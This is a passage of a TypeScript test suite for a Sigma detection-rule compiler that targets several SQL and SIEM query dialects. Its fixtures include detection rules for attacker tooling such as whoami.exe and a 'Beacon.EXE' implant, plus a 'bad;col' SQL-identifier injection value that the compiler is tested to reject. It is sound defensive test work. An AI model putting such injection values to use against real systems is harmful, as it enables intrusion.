        ['message', { column: 'raw_message', fieldType: 'string', canonicalField: 'raw_message' }],
      ]),
      unmappedFieldAliases: new Map(),
      allowArbitraryUnmappedKeys: false,
    };
    const securityReg = new SigmaSchemaRegistry(securityEventProfile);

    const psModYaml = `
title: SecurityEvent Numeric EventID Subcategory
id: p1-4-sec-ev-01
logsource:
  product: windows
  category: ps_module
detection:
  sel:
    ScriptBlockText|contains: 'Host'
  condition: sel
`;

    const secSq = compileSigmaRule(psModYaml, { targetDialect: 'sqlite', schemaRegistry: securityReg });
    const secDk = compileSigmaRule(psModYaml, { targetDialect: 'duckdb', schemaRegistry: securityReg });
    const secDsl = compileSigmaRule(psModYaml, { targetDialect: 'opensearch_dsl', schemaRegistry: securityReg });
    assert.equal(secSq.valid, true, secSq.errors.join('; '));
    assert.equal(secDk.valid, true, secDk.errors.join('; '));
    assert.equal(secDsl.valid, true, secDsl.errors.join('; '));

    assert.ok(secSq.whereClause.includes('EventID IN (?)'));
    assert.deepEqual(secSq.params, [4103, '%Host%']);
    assert.equal(secSq.referencedColumns.includes('logsource_product'), false);
    assert.equal(secSq.referencedColumns.includes('logsource_category'), false);
    assert.ok(secSq.referencedColumns.includes('EventID'));
    assert.match(JSON.stringify(secDsl.compiledQueryJson), /"terms":\{"EventID":\[4103\]\}/);

    const secSpl = compileSigmaRuleWithPlugin(psModYaml, splunkSplDialectPlugin, { schemaRegistry: securityReg });
    const secKql = compileSigmaRuleWithPlugin(psModYaml, kqlDialectPlugin, { schemaRegistry: securityReg });
    const secAql = compileSigmaRuleWithPlugin(psModYaml, qradarAqlDialectPlugin, { schemaRegistry: securityReg });
    assert.equal(secSpl.valid, true, secSpl.errors.join('; '));
    assert.equal(secKql.valid, true, secKql.errors.join('; '));
    assert.equal(secAql.valid, true, secAql.errors.join('; '));
    assert.ok(secSpl.query.includes('EventID=4103'));
    assert.ok(secKql.query.includes('EventID == 4103'));
    assert.ok(secAql.query.includes('EventID = 4103'));
    assert.equal(secSpl.referencedFields.includes('logsource_product'), false);
    assert.equal(secSpl.referencedFields.includes('logsource_category'), false);
    assert.ok(secSpl.referencedFields.includes('EventID'));

    // End-to-end 3-engine evaluation on schema without logsource_product / logsource_category columns
    const secEvents: Array<Record<string, unknown>> = [
      {
        event_uid: 'sec-hit-4103',
        EventID: 4103,
        Channel: 'Microsoft-Windows-PowerShell/Operational',
        script_block: 'HostApplication=powershell.exe',
        raw_message: 'module log',
      },
      {
        event_uid: 'sec-miss-4104',
        EventID: 4104,
        Channel: 'Microsoft-Windows-PowerShell/Operational',
        script_block: 'HostApplication=powershell.exe',
        raw_message: 'script log',
      },
    ];
    const sqSecEng = new SqliteSigmaEngine({ schemaRegistry: securityReg });
    const dkSecEng = await DuckDbSigmaEngine.create({ threads: 1, schemaRegistry: securityReg });
    const dslSecEng = new InMemoryOpenSearchDslEngine({ schemaRegistry: securityReg });
    try {
      sqSecEng.loadEvents(secEvents);
      await dkSecEng.loadEvents(secEvents);
      dslSecEng.loadEvents(secEvents);

      assert.deepEqual(sqSecEng.evaluateRule(secSq).matchedEventUids, ['sec-hit-4103']);
      assert.deepEqual((await dkSecEng.evaluateRule(secDk)).matchedEventUids, ['sec-hit-4103']);
      assert.deepEqual((await dkSecEng.evaluateBatch([secDk])).matchesByRuleId[secDk.ruleId], ['sec-hit-4103']);
      assert.deepEqual(dslSecEng.evaluateRule(secDsl).matchedEventUids, ['sec-hit-4103']);
    } finally {
      sqSecEng.close();
      dkSecEng.close();
    }

    // 2. Custom product/category columns with eventCode: null
    const customCatReg = createDefaultSchemaRegistry().extend({
      id: 'custom-cat-only-v1',
      extraColumns: [
        { name: 'vendor_prod', type: 'string' },
        { name: 'vendor_cat', type: 'string' },
      ],
      logsourceColumns: {
        product: 'vendor_prod',
        category: 'vendor_cat',
        eventCode: null,
      },
    });
    const catOnlySq = compileSigmaRule(psModYaml, { targetDialect: 'sqlite', schemaRegistry: customCatReg });
    const catOnlyDsl = compileSigmaRule(psModYaml, { targetDialect: 'opensearch_dsl', schemaRegistry: customCatReg });
    const catOnlySpl = compileSigmaRuleWithPlugin(psModYaml, splunkSplDialectPlugin, { schemaRegistry: customCatReg });
    assert.equal(catOnlySq.valid, true, catOnlySq.errors.join('; '));
    assert.equal(catOnlyDsl.valid, true, catOnlyDsl.errors.join('; '));
    assert.equal(catOnlySpl.valid, true, catOnlySpl.errors.join('; '));
    assert.ok(catOnlySq.whereClause.includes('vendor_prod = ?'));
    assert.ok(catOnlySq.whereClause.includes('(vendor_cat = ? OR vendor_cat = ?)'));
    assert.equal(catOnlySq.referencedColumns.includes('event_code'), false);
    assert.ok(catOnlyDsl.referencedColumns.includes('vendor_prod'));
    assert.ok(catOnlyDsl.referencedColumns.includes('vendor_cat'));
    assert.equal(catOnlyDsl.referencedColumns.includes('event_code'), false);

    // 3. omitLogsourcePredicates: true skips all logsource clauses & referenced columns
    const omitReg = createDefaultSchemaRegistry().extend({
      id: 'omit-logsource-v1',
      omitLogsourcePredicates: true,
    });
    for (const dialect of ['sqlite', 'duckdb', 'opensearch_dsl'] as const) {
      const res = compileSigmaRule(psModYaml, { targetDialect: dialect, schemaRegistry: omitReg });
      assert.equal(res.valid, true, res.errors.join('; '));
      assert.equal(res.referencedColumns.includes('logsource_product'), false);
      assert.equal(res.referencedColumns.includes('logsource_category'), false);
      assert.equal(res.referencedColumns.includes('event_code'), false);
      assert.equal(res.referencedFields?.includes('logsource_product'), false);
      assert.equal(res.whereClause.includes('logsource_'), false);
      if (res.compiledQueryJson) {
        assert.equal(JSON.stringify(res.compiledQueryJson).includes('logsource_'), false);
      }
    }
    for (const plugin of [splunkSplDialectPlugin, kqlDialectPlugin, qradarAqlDialectPlugin]) {
      const res = compileSigmaRuleWithPlugin(psModYaml, plugin, { schemaRegistry: omitReg });
      assert.equal(res.valid, true, res.errors.join('; '));
      assert.equal(res.referencedFields.includes('logsource_product'), false);
      assert.equal(res.referencedFields.includes('logsource_category'), false);
      assert.equal(res.referencedFields.includes('event_code'), false);
      assert.equal(res.query.includes('logsource_'), false);
    }

    // 4. Bypassed unsafe logsourceColumns rejected by assertSafeSqlIdentifier across compiler, DSL, and plugins
    const unsafeRegistryStub = {
      resolveField: (f: string) => securityReg.resolveField(f),
      getProfile: () => ({
        ...securityEventProfile,
        logsourceColumns: { product: 'bad;col', category: null, eventCode: null },
      }),
    } as unknown as SigmaSchemaRegistry;
    const unsafeRes = compileSigmaRule(psModYaml, {
      targetDialect: 'sqlite',
      schemaRegistry: unsafeRegistryStub,
    });
    assert.equal(unsafeRes.valid, false);
    assert.match(unsafeRes.errors[0] ?? '', /^ERR_SIGMA_INVALID_SQL_IDENTIFIER:/);

    const unsafeDslRes = compileSigmaRule(psModYaml, {
      targetDialect: 'opensearch_dsl',
      schemaRegistry: unsafeRegistryStub,
    });
    assert.equal(unsafeDslRes.valid, false);
    assert.match(unsafeDslRes.errors[0] ?? '', /^ERR_SIGMA_INVALID_SQL_IDENTIFIER:/);

    const unsafePluginRes = compileSigmaRuleWithPlugin(psModYaml, splunkSplDialectPlugin, {
      schemaRegistry: unsafeRegistryStub,
    });
    assert.equal(unsafePluginRes.valid, false);
    assert.match(unsafePluginRes.errors[0] ?? '', /^ERR_SIGMA_INVALID_SQL_IDENTIFIER:/);
  });

  it('compileSigma() unifies all 6 built-in dialects, defaults to sqlite, forwards strictRegexCompatibility, and fails closed', () => {
    const ruleYaml = `
title: Unified Compile Facade Check
id: unified-facade-01
logsource:
  product: windows
  category: process_creation
detection:
  sel:
    Image|endswith: '\\whoami.exe'
  condition: sel
`;

    // Omitted dialect defaults to sqlite
    const defaultRes = compileSigma(ruleYaml);
    assert.equal(defaultRes.kind, 'core');
    assert.equal(defaultRes.valid, true);
    assert.equal(defaultRes.dialect, 'sqlite');
    assert.equal(defaultRes.isCorrelation, false);
    assert.equal(defaultRes.title, 'Unified Compile Facade Check');
    assert.equal(defaultRes.ruleId, 'unified-facade-01');
    assert.equal(typeof defaultRes.query, 'string');
    assert.equal(defaultRes.coreResult?.sql, defaultRes.query);
    assert.deepEqual(defaultRes.errors, []);

    // All 6 built-in dialects (including trimmed/mixed-case specifiers and targetDialect precedence)
    for (const [spec, expectedKind, expectedDialect] of [
      ['SQLITE', 'core', 'sqlite'],
      ['duckdb', 'core', 'duckdb'],
      ['opensearch_dsl', 'core', 'opensearch_dsl'],
      ['  Splunk_SPL  ', 'plugin', 'splunk_spl'],
      ['sentinel_kql', 'plugin', 'sentinel_kql'],
      ['qradar_aql', 'plugin', 'qradar_aql'],
    ] as const) {
      const res = compileSigma(ruleYaml, {
        targetDialect: spec as never,
        dialect: 'duckdb',
        indexName: 'sec_idx',
        tableName: 'sec_events',
      });
      assert.equal(res.valid, true, `${spec}: ${res.errors.join('; ')}`);
      assert.equal(res.kind, expectedKind);
      assert.equal(res.dialect, expectedDialect);
      assert.equal(res.isCorrelation, false);
      if (expectedDialect === 'opensearch_dsl') {
        assert.equal(typeof res.query, 'object');
        assert.deepEqual(res.query, res.coreResult?.compiledQueryJson);
      } else {
        assert.equal(typeof res.query, 'string');
        assert.ok((res.query as string).length > 0);
      }
      if (expectedKind === 'plugin') {
        assert.ok(res.pluginResult);
        assert.equal(res.pluginResult.dialectId, expectedDialect);
      }
    }

    // Custom plugin object through compileSigma()
    const customEchoPlugin = defineSigmaDialectPlugin({
      id: 'custom_echo',
      displayName: 'Custom Echo',
      queryLanguage: 'ECHO',
      compileDetectionRule(ctx) {
        return {
          query: `ECHO ${ctx.tableName} ${ctx.rule.title}`,
          params: ['p1'],
          referencedFields: ['process_name'],
          metadata: { customTag: 'ok' },
        };
      },
    });
    const customRes = compileSigma(ruleYaml, { dialect: customEchoPlugin, tableName: 'my_events' });
    assert.equal(customRes.kind, 'plugin');
    assert.equal(customRes.valid, true);
    assert.equal(customRes.query, 'ECHO my_events Unified Compile Facade Check');
    assert.deepEqual(customRes.params, ['p1']);
    assert.equal(customRes.paramCount, 1);
    assert.deepEqual(customRes.metadata, { customTag: 'ok' });

    // strictRegexCompatibility warnings and fail-closed enforcement on plugin & core paths
    const wordBoundaryYaml = `
title: Lucene Word Boundary Regex
id: unified-strict-re-01
logsource:
  product: windows
detection:
  sel:
    CommandLine|re: '\\bwhoami\\b'
  condition: sel
`;
    const nonStrictSpl = compileSigma(wordBoundaryYaml, { dialect: 'splunk_spl' });
    assert.equal(nonStrictSpl.valid, true);
    assert.ok(
      nonStrictSpl.regexCompatibilityWarnings?.some((w) => w.kind === 'word_boundary'),
      'Expected word_boundary warning on non-strict plugin compile',
    );
    const strictSpl = compileSigma(wordBoundaryYaml, {
      dialect: 'splunk_spl',
      strictRegexCompatibility: true,
    });
    assert.equal(strictSpl.valid, false);
    assert.equal(strictSpl.query, '');
    assert.deepEqual(strictSpl.params, []);
    assert.match(strictSpl.errors[0] ?? '', /^ERR_SIGMA_REGEX_UNSUPPORTED_LUCENE:/);

    // Invalid dialect, invalid non-string dialect, invalid plugin, throwing plugin, and invalid YAML
    const badDialect = compileSigma(ruleYaml, { dialect: 'no_such_dialect' as never });
    assert.equal(badDialect.valid, false);
    assert.match(badDialect.errors[0] ?? '', /^ERR_SIGMA_DIALECT_MISMATCH:/);

    const nullDialect = compileSigma(ruleYaml, { targetDialect: null as never });
    assert.equal(nullDialect.valid, false);
    assert.match(nullDialect.errors[0] ?? '', /^ERR_SIGMA_DIALECT_MISMATCH:/);

    const badPlugin = compileSigma(ruleYaml, { dialect: { id: 'bad plugin!' } as never });
    assert.equal(badPlugin.kind, 'plugin');
    assert.equal(badPlugin.valid, false);
    assert.match(badPlugin.errors[0] ?? '', /^ERR_SIGMA_PLUGIN_INVALID:/);

    const throwingPlugin = compileSigma(ruleYaml, {
      dialect: {
        id: 'throws_err',
        displayName: 'Throws',
        queryLanguage: 'X',
        compileDetectionRule() {
          throw new Error('ERR_CUSTOM_FAIL: boom');
        },
      },
    });
    assert.equal(throwingPlugin.valid, false);
    assert.match(throwingPlugin.errors[0] ?? '', /ERR_CUSTOM_FAIL: boom/);

    const badYamlSql = compileSigma(':::bad: [yaml', { dialect: 'sqlite' });
    assert.equal(badYamlSql.valid, false);
    assert.equal(badYamlSql.query, '');
    assert.match(badYamlSql.errors[0] ?? '', /^ERR_SIGMA_/);

    const badYamlDsl = compileSigma(':::bad: [yaml', { dialect: 'opensearch_dsl' });
    assert.equal(badYamlDsl.valid, false);
    assert.deepEqual(badYamlDsl.query, { match_none: {} });
    assert.match(badYamlDsl.errors[0] ?? '', /^ERR_SIGMA_/);
  });

  it('createSqlDialectHooks() builds a <= 25-LOC Postgres $1..$N SQL plugin supporting full modifiers and stateless multi-call reuse', () => {
    const hooks = createSqlDialectHooks({ placeholder: (i) => `$${i}` });
    const pgPlugin = defineSigmaDialectPlugin({
      id: 'postgres_sql',
      displayName: 'PostgreSQL',
      queryLanguage: 'SQL',
      compileDetectionRule(ctx) {
        const { logsourceClauses, conditionClause, params, referencedFields } =
          compileRuleToDialectQuery(ctx, hooks);
        return {
          query: `SELECT * FROM ${ctx.tableName} WHERE ${[...logsourceClauses, conditionClause].join(' AND ')}`,
          params,
          referencedFields,
        };
      },
    });

    const pgRuleYaml = `
title: Postgres Comprehensive Hook Parity
id: pg-hooks-01
logsource:
  product: windows
  category: process_creation
detection:
  sel_str:
    CommandLine|contains: '100%_val'
    ParentCommandLine|startswith: 'cmd.exe'
    Image|endswith|cased: '\\Beacon.EXE'
    TargetFilename: 'C:\\Temp\\foo*bar?.dll'
  sel_ops:
    OriginalFileName|re|i: '^beacon\\.exe$'
    SourceIp|cidr: '10.0.0.0/8'
    DestinationPort|gt: 443
    ScriptBlockText|exists: true
    Hashes: null
    User|neq: 'SYSTEM'
    HasFullTrust: true
  sel_kw:
    - 'suspicious_kw'
  sel_kw_mod:
    '|contains|all':
      - 'alpha'
      - 'beta'
  condition: (2 of sel_*) and (1 of sel_*) and not sel_kw
`;

    const res1 = compileSigma(pgRuleYaml, { dialect: pgPlugin, tableName: 'pg_ocsf_events' });
    assert.equal(res1.valid, true, res1.errors.join('; '));
    assert.equal(res1.kind, 'plugin');
    assert.equal(res1.dialect, 'postgres_sql');

    const sql1 = res1.query as string;
    assert.ok(sql1.startsWith('SELECT * FROM pg_ocsf_events WHERE '));
    assert.match(sql1, /\$1/);
    assert.match(sql1, /ILIKE \$\d+ ESCAPE '\\'/);
    assert.match(sql1, /LIKE \$\d+ ESCAPE '\\'/);
    assert.match(sql1, /REGEXP_LIKE\(original_file_name, \$\d+\)/);
    assert.match(sql1, /CIDR_MATCH\(src_ip, \$\d+\)/);
    assert.match(sql1, /dst_port > \$\d+/);
    assert.match(sql1, /script_block IS NOT NULL/);
    assert.match(sql1, /hashes IS NULL/);
    assert.match(sql1, /\(actor_user_name IS NULL OR NOT \(LOWER\(actor_user_name\) = LOWER\(\$\d+\)\)\)/);
    assert.match(sql1, /LOWER\(unmapped_attrs->>'HasFullTrust'\) = LOWER\(\$\d+\)/);
    assert.match(
      sql1,
      /CASE WHEN \(.*\) THEN 1 ELSE 0 END \+ CASE WHEN \(.*\) THEN 1 ELSE 0 END \+ CASE WHEN \(.*\) THEN 1 ELSE 0 END \+ CASE WHEN \(.*\) THEN 1 ELSE 0 END\) >= \$\d+/,
    );
    assert.match(sql1, /\(NOT COALESCE\(\(.*\), FALSE\)\)/);
    assert.ok(res1.params.includes('%alpha%'));
    assert.ok(res1.params.includes('%beta%'));

    // Every $1..$N placeholder index matches params.length cleanly
    const maxPh1 = Math.max(...[...sql1.matchAll(/\$(\d+)/g)].map((m) => Number(m[1])));
    assert.equal(maxPh1, res1.params.length);
    assert.ok(res1.params.includes('%100\\%\\_val%'));
    assert.ok(res1.params.includes('cmd.exe%'));
    assert.ok(res1.params.includes('%\\\\Beacon.EXE'));
    assert.ok(res1.params.includes('C:\\\\Temp\\\\foo%bar_.dll'));
    assert.ok(res1.params.includes('(?i)^beacon\\.exe$'));
    assert.ok(res1.params.includes('10.0.0.0/8'));
    assert.ok(res1.params.includes(443));
    assert.ok(res1.params.includes('SYSTEM'));
    assert.ok(res1.params.includes('true'));
    assert.ok(res1.params.includes('%suspicious\\_kw%'));
    assert.ok(res1.params.includes(2));

    // Stateless multi-call reuse resets $1 on subsequent compileSigma() calls
    const simpleYaml = `
title: Multi-call Reset Check
id: pg-hooks-02
logsource:
  product: windows
detection:
  sel:
    Image|cased: 'C:\\Windows\\cmd.exe'
  condition: sel
`;
    const res2 = compileSigma(simpleYaml, { dialect: pgPlugin });
    assert.equal(res2.valid, true, res2.errors.join('; '));
    assert.equal(
      res2.query,
      'SELECT * FROM ocsf_events WHERE logsource_product = $1 AND process_name = $2',
    );
    assert.deepEqual(res2.params, ['windows', 'C:\\Windows\\cmd.exe']);

    // Default '?' hooks + custom overrides
    const customHooks = createSqlDialectHooks({
      ilikeOperator: 'LIKE',
      likeEscapeClause: '',
      caseInsensitiveEquals: (f, ph) => `${f} =* ${ph}`,
      renderCidr: (t, cidr, params) => {
        params.push(cidr);
        return `NET_CONTAINS(${t.column}, ?)`;
      },
      overrides: {
        renderExists: (t, want) => `${t.column} ${want ? 'EXISTS' : 'MISSING'}`,
      },
    });
    const customPlugin = defineSigmaDialectPlugin({
      id: 'custom_sql_overrides',
      displayName: 'Custom SQL Overrides',
      queryLanguage: 'SQL',
      compileDetectionRule(ctx) {
        const r = compileRuleToDialectQuery(ctx, customHooks);
        return {
          query: [...r.logsourceClauses, r.conditionClause].join(' AND '),
          params: r.params,
          referencedFields: r.referencedFields,
        };
      },
    });
    const ovRes = compileSigma(
      `
title: Default Placeholder & Overrides
logsource:
  product: windows
detection:
  sel:
    Image: 'foo'
    CommandLine|contains: 'bar'
    SourceIp|cidr: '192.0.2.0/24'
    ParentImage|exists: false
  condition: sel
`,
      { dialect: customPlugin },
    );
    assert.equal(ovRes.valid, true, ovRes.errors.join('; '));
    assert.match(ovRes.query as string, /process_name =\* \?/);
    assert.match(ovRes.query as string, /process_cmd_line LIKE \?/);
    assert.equal((ovRes.query as string).includes('ESCAPE'), false);
    assert.match(ovRes.query as string, /NET_CONTAINS\(src_ip, \?\)/);
    assert.match(ovRes.query as string, /parent_process_name MISSING/);
    assert.deepEqual(ovRes.params, ['windows', 'foo', '%bar%', '192.0.2.0/24']);
  });

  it('preserves 3-dialect parity on multi-group (?:...), 996-char ([a-z]){16}... expansion, and (?<name>...) while rejecting mid-pattern (?i:...) in OpenSearch DSL', async () => {
    const multiGroupPat = '(?:a)(?:b)(?:c)(?:d)(?:e)(?:f)[ab]{256}';
    const multiGroupLucene = translatePcreToLuceneRegexp(multiGroupPat, []);
    assert.equal(multiGroupLucene.lucenePattern, '.*(a)(b)(c)(d)(e)(f)[ab]{256}.*');

    const digitClass = `[${'0123456789'.repeat(32)}0123]`;
    const pat996 = `([a-z]){16}(${digitClass})(${digitClass})(${digitClass})x`;
    assert.equal(pat996.length, 996);
    const lucene996 = translatePcreToLuceneRegexp(pat996, []);
    assert.equal(lucene996.lucenePattern.length, 1000);

    const namedPat = '^(?<verb>get|put)_(?<target>[a-z0-9_]+)$';
    const namedLucene = translatePcreToLuceneRegexp(namedPat, []);
    assert.equal(namedLucene.lucenePattern, '(get|put)_([a-z0-9_]+)');
    assert.equal(namedLucene.lucenePattern.includes('(?<'), false);

    const mixedNamedMultiPat = '^(?<p1>a)(?:b)(?<p2>c)(?:d)(?<p3>e)(?:f)[ab]{256}$';
    const ab256 = 'ab'.repeat(128);
    const ab255 = `${'ab'.repeat(127)}a`;

    const sq = new SqliteSigmaEngine();
    const dk = await DuckDbSigmaEngine.create({ threads: 1 });
    const dsl = new InMemoryOpenSearchDslEngine();
    try {
      const evs: OcsfEventRecord[] = [
        makeEvent({ event_uid: 'ev-mg-hit', process_cmd_line: `xxabcdef${ab256}yy` }),
        makeEvent({ event_uid: 'ev-mg-miss', process_cmd_line: `xxabcdef${ab255}yy` }),
        makeEvent({ event_uid: 'ev-996-hit', process_cmd_line: 'pre-abcdefghijklmnop123x-post' }),
        makeEvent({ event_uid: 'ev-996-miss', process_cmd_line: 'pre-abcdefghijklmno123x-post' }),
        makeEvent({ event_uid: 'ev-named-hit1', process_cmd_line: 'get_item42' }),
        makeEvent({ event_uid: 'ev-named-hit2', process_cmd_line: 'put_data01' }),
        makeEvent({ event_uid: 'ev-named-miss', process_cmd_line: 'xget_item42' }),
        makeEvent({ event_uid: 'ev-mixed-hit', process_cmd_line: `abcdef${ab256}` }),
        makeEvent({ event_uid: 'ev-mixed-miss', process_cmd_line: `abcdef${ab255}` }),
        makeEvent({ event_uid: 'ev-scoped-upper', process_cmd_line: 'ADMIN' }),
        makeEvent({ event_uid: 'ev-scoped-lower', process_cmd_line: 'admin' }),
        makeEvent({ event_uid: 'ev-scoped-other', process_cmd_line: 'guest' }),
      ];
      sq.loadEvents(evs);
      await dk.loadEvents(evs);
      dsl.loadEvents(evs);

      const mkRule = (id: string, pat: string): string => `
title: Parity ${id}
id: ${id}
logsource:
  product: windows
  category: process_creation
detection:
  sel:
    CommandLine|re: ${JSON.stringify(pat)}
  condition: sel
`;
      const cases: ReadonlyArray<readonly [string, string, readonly string[], boolean]> = [
        ['multi-noncap', multiGroupPat, ['ev-mg-hit', 'ev-mixed-hit'], true],
        ['expand-996', pat996, ['ev-996-hit'], true],
        ['named-cap', namedPat, ['ev-named-hit1', 'ev-named-hit2'], false],
        ['mixed-named-256', mixedNamedMultiPat, ['ev-mixed-hit'], false],
        ['leading-inline-i', '(?i)^admin$', ['ev-scoped-upper', 'ev-scoped-lower'], true],
      ];

      for (const [id, pat, expected, checkDuckDb] of cases) {
        const yaml = mkRule(id, pat);
        const cSq = compileSigmaRule(yaml, { targetDialect: 'sqlite' });
        const cDsl = compileSigmaRule(yaml, { targetDialect: 'opensearch_dsl' });
        assert.equal(cSq.valid, true, `${id} sqlite: ${cSq.errors.join('; ')}`);
        assert.equal(cDsl.valid, true, `${id} opensearch_dsl: ${cDsl.errors.join('; ')}`);
        assert.deepEqual([...sq.evaluateRule(cSq).matchedEventUids].sort(), [...expected].sort(), `${id} sqlite`);
        assert.deepEqual([...dsl.evaluateRule(cDsl).matchedEventUids].sort(), [...expected].sort(), `${id} dsl`);
        if (checkDuckDb) {
          const cDk = compileSigmaRule(yaml, { targetDialect: 'duckdb' });
          assert.equal(cDk.valid, true, `${id} duckdb: ${cDk.errors.join('; ')}`);
          assert.deepEqual([...(await dk.evaluateRule(cDk)).matchedEventUids].sort(), [...expected].sort(), `${id} duckdb`);
        }
      }

      // Scoped (?i:...) / mid-pattern (?imsx-) fail closed in OpenSearch DSL translator & compiler;
      // SQLite (V8) & DuckDB fail closed on Node 22 and match with parity on Node 24 ES2025 (?i:...) while failing closed on unscoped mid-pattern (?i)
      let supportsScopedModifiers = true;
      try {
        new RegExp('(?i:a)');
      } catch {
        supportsScopedModifiers = false;
      }

      for (const unsupportedPat of ['(?i:admin)', 'prefix_(?i:admin)', 'prefix_(?-i:ADMIN)', 'prefix_(?i)admin']) {
        assert.throws(
          () => translatePcreToLuceneRegexp(unsupportedPat, []),
          (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_SIGMA_REGEX_UNSUPPORTED_LUCENE),
          `Expected ERR_SIGMA_REGEX_UNSUPPORTED_LUCENE for ${unsupportedPat}`,
        );
        const docs = parseYamlDocuments(mkRule('scoped-dsl-direct', unsupportedPat));
        const parsedRule = validateDetectionRuleObject(docs[0]!);
        assert.throws(
          () =>
            compileValidatedDetectionRuleToOpenSearchDsl(
              parsedRule,
              normalizeLogsource(parsedRule.logsource),
              parseCondition('sel'),
            ),
          (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_SIGMA_REGEX_UNSUPPORTED_LUCENE),
          `Expected DSL compiler ERR_SIGMA_REGEX_UNSUPPORTED_LUCENE for ${unsupportedPat}`,
        );

        const compDsl = compileSigmaRule(mkRule('scoped-opensearch_dsl', unsupportedPat), {
          targetDialect: 'opensearch_dsl',
        });
        assert.equal(compDsl.valid, false, `Expected opensearch_dsl fail-closed for ${unsupportedPat}`);

        const compSq = compileSigmaRule(mkRule('scoped-sqlite', unsupportedPat), {
          targetDialect: 'sqlite',
        });
        const compDk = compileSigmaRule(mkRule('scoped-duckdb', unsupportedPat), {
          targetDialect: 'duckdb',
        });
        if (!supportsScopedModifiers || unsupportedPat === 'prefix_(?i)admin') {
          assert.equal(compSq.valid, false, `Expected sqlite fail-closed for ${unsupportedPat}`);
          assert.equal(compDk.valid, false, `Expected duckdb fail-closed for ${unsupportedPat}`);
        } else {
          assert.equal(compSq.valid, true, `Expected Node 24 ES2025 sqlite compile for ${unsupportedPat}`);
          assert.equal(compDk.valid, true, `Expected Node 24 ES2025 duckdb compile for ${unsupportedPat}`);
          const sqHits = [...sq.evaluateRule(compSq).matchedEventUids].sort();
          const dkHits = [...(await dk.evaluateRule(compDk)).matchedEventUids].sort();
          assert.deepEqual(sqHits, dkHits, `Expected sqlite/duckdb parity for ${unsupportedPat}`);
          if (unsupportedPat === '(?i:admin)') {
            assert.deepEqual(sqHits, ['ev-scoped-lower', 'ev-scoped-upper']);
          }
        }
      }
    } finally {
      sq.close();
      dk.close();
    }
  });

  it('aborts > 4 MiB newline-free NDJSON streams with ERR_CLI_IO, wraps FS errors, preserves callback/JSON errors, and keeps DuckDbSigmaEngine.close() idempotent', async () => {
    assert.equal(MAX_NDJSON_LINE_CHARS, 4 * 1024 * 1024);

    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'j-sigma-ndjson-hygiene-'));
    const missingPath = path.join(tmpDir, 'non-existent-events.jsonl');
    const exact4MiBPath = path.join(tmpDir, 'exact-4mib.jsonl');
    const over4MiBNewlinePath = path.join(tmpDir, 'over-4mib-line.jsonl');
    const giantNoNewlinePath = path.join(tmpDir, 'giant-16mib-no-nl.jsonl');
    const badJsonPath = path.join(tmpDir, 'bad-json.jsonl');
    const multiLinePath = path.join(tmpDir, 'multi-line.jsonl');

    const exactPrefix = '{"event_uid":"ev-4m-exact","raw_message":"';
    const exactSuffix = '"}';
    const exactLine =
      exactPrefix +
      'x'.repeat(MAX_NDJSON_LINE_CHARS - exactPrefix.length - exactSuffix.length) +
      exactSuffix;
    assert.equal(exactLine.length, MAX_NDJSON_LINE_CHARS);
    fs.writeFileSync(exact4MiBPath, `${exactLine}\n`, 'utf8');
    fs.writeFileSync(over4MiBNewlinePath, `${exactLine} \n`, 'utf8');
    fs.writeFileSync(giantNoNewlinePath, 'z'.repeat(16 * 1024 * 1024), 'utf8');
    fs.writeFileSync(badJsonPath, '{"event_uid":"ok"}\n{not-valid-json\n', 'utf8');
    fs.writeFileSync(
      multiLinePath,
      [
        JSON.stringify(makeEvent({ event_uid: 'ml-1' })),
        JSON.stringify(makeEvent({ event_uid: 'ml-2' })),
        JSON.stringify(makeEvent({ event_uid: 'ml-3' })),
        JSON.stringify(makeEvent({ event_uid: 'ml-4' })),
      ].join('\n') + '\n',
      'utf8',
    );

    const sq = new SqliteSigmaEngine();
    const dk = await DuckDbSigmaEngine.create({ threads: 1 });
    try {
      // Missing file and directory paths emit ERR_CLI_IO
      for (const badPath of [missingPath, tmpDir]) {
        await assert.rejects(
          () => sq.loadFromNdjsonStream(badPath),
          (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_CLI_IO),
        );
        await assert.rejects(
          () => dk.loadFromNdjsonStream(badPath),
          (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_CLI_IO),
        );
      }

      // Exact 4 MiB boundary succeeds cleanly; > 4 MiB (with or without newline) aborts with ERR_CLI_IO
      assert.equal((await sq.loadFromNdjsonStream(exact4MiBPath)).loadedRows, 1);
      assert.equal((await dk.loadFromNdjsonStream(exact4MiBPath)).loadedRows, 1);

      for (const hugePath of [over4MiBNewlinePath, giantNoNewlinePath]) {
        await assert.rejects(
          () => sq.loadFromNdjsonStream(hugePath),
          (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_CLI_IO),
        );
        await assert.rejects(
          () => dk.loadFromNdjsonStream(hugePath),
          (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_CLI_IO),
        );
      }

      // SyntaxError and downstream callback errors rethrow untouched (not wrapped as ERR_CLI_IO)
      await assert.rejects(() => sq.loadFromNdjsonStream(badJsonPath), SyntaxError);
      await assert.rejects(() => dk.loadFromNdjsonStream(badJsonPath), SyntaxError);

      await assert.rejects(
        () =>
          sq.loadFromNdjsonStream(multiLinePath, {
            onBatch: () => {
              throw new TypeError('custom sqlite batch callback failure');
            },
          }),
        (err: unknown) => err instanceof TypeError && err.message === 'custom sqlite batch callback failure',
      );
      await assert.rejects(
        () =>
          dk.loadFromNdjsonStream(multiLinePath, {
            onBatch: () => {
              throw new TypeError('custom duckdb batch callback failure');
            },
          }),
        (err: unknown) => err instanceof TypeError && err.message === 'custom duckdb batch callback failure',
      );

      // maxLines inside single 64 KiB chunk stops strictly at requested row count
      const sqMax = new SqliteSigmaEngine();
      const dkMax = await DuckDbSigmaEngine.create({ threads: 1 });
      try {
        const sqMaxRes = await sqMax.loadFromNdjsonStream(multiLinePath, { maxLines: 2 });
        const dkMaxRes = await dkMax.loadFromNdjsonStream(multiLinePath, { maxLines: 2 });
        assert.equal(sqMaxRes.loadedRows, 2);
        assert.equal(dkMaxRes.loadedRows, 2);
        assert.equal(sqMax.countEvents(), 2);
        assert.equal(await dkMax.countEvents(), 2);
      } finally {
        sqMax.close();
        // Idempotent close(): repeated close calls must not throw
        dkMax.close();
        assert.doesNotThrow(() => dkMax.close());
        assert.doesNotThrow(() => dkMax.close());
      }
    } finally {
      sq.close();
      dk.close();
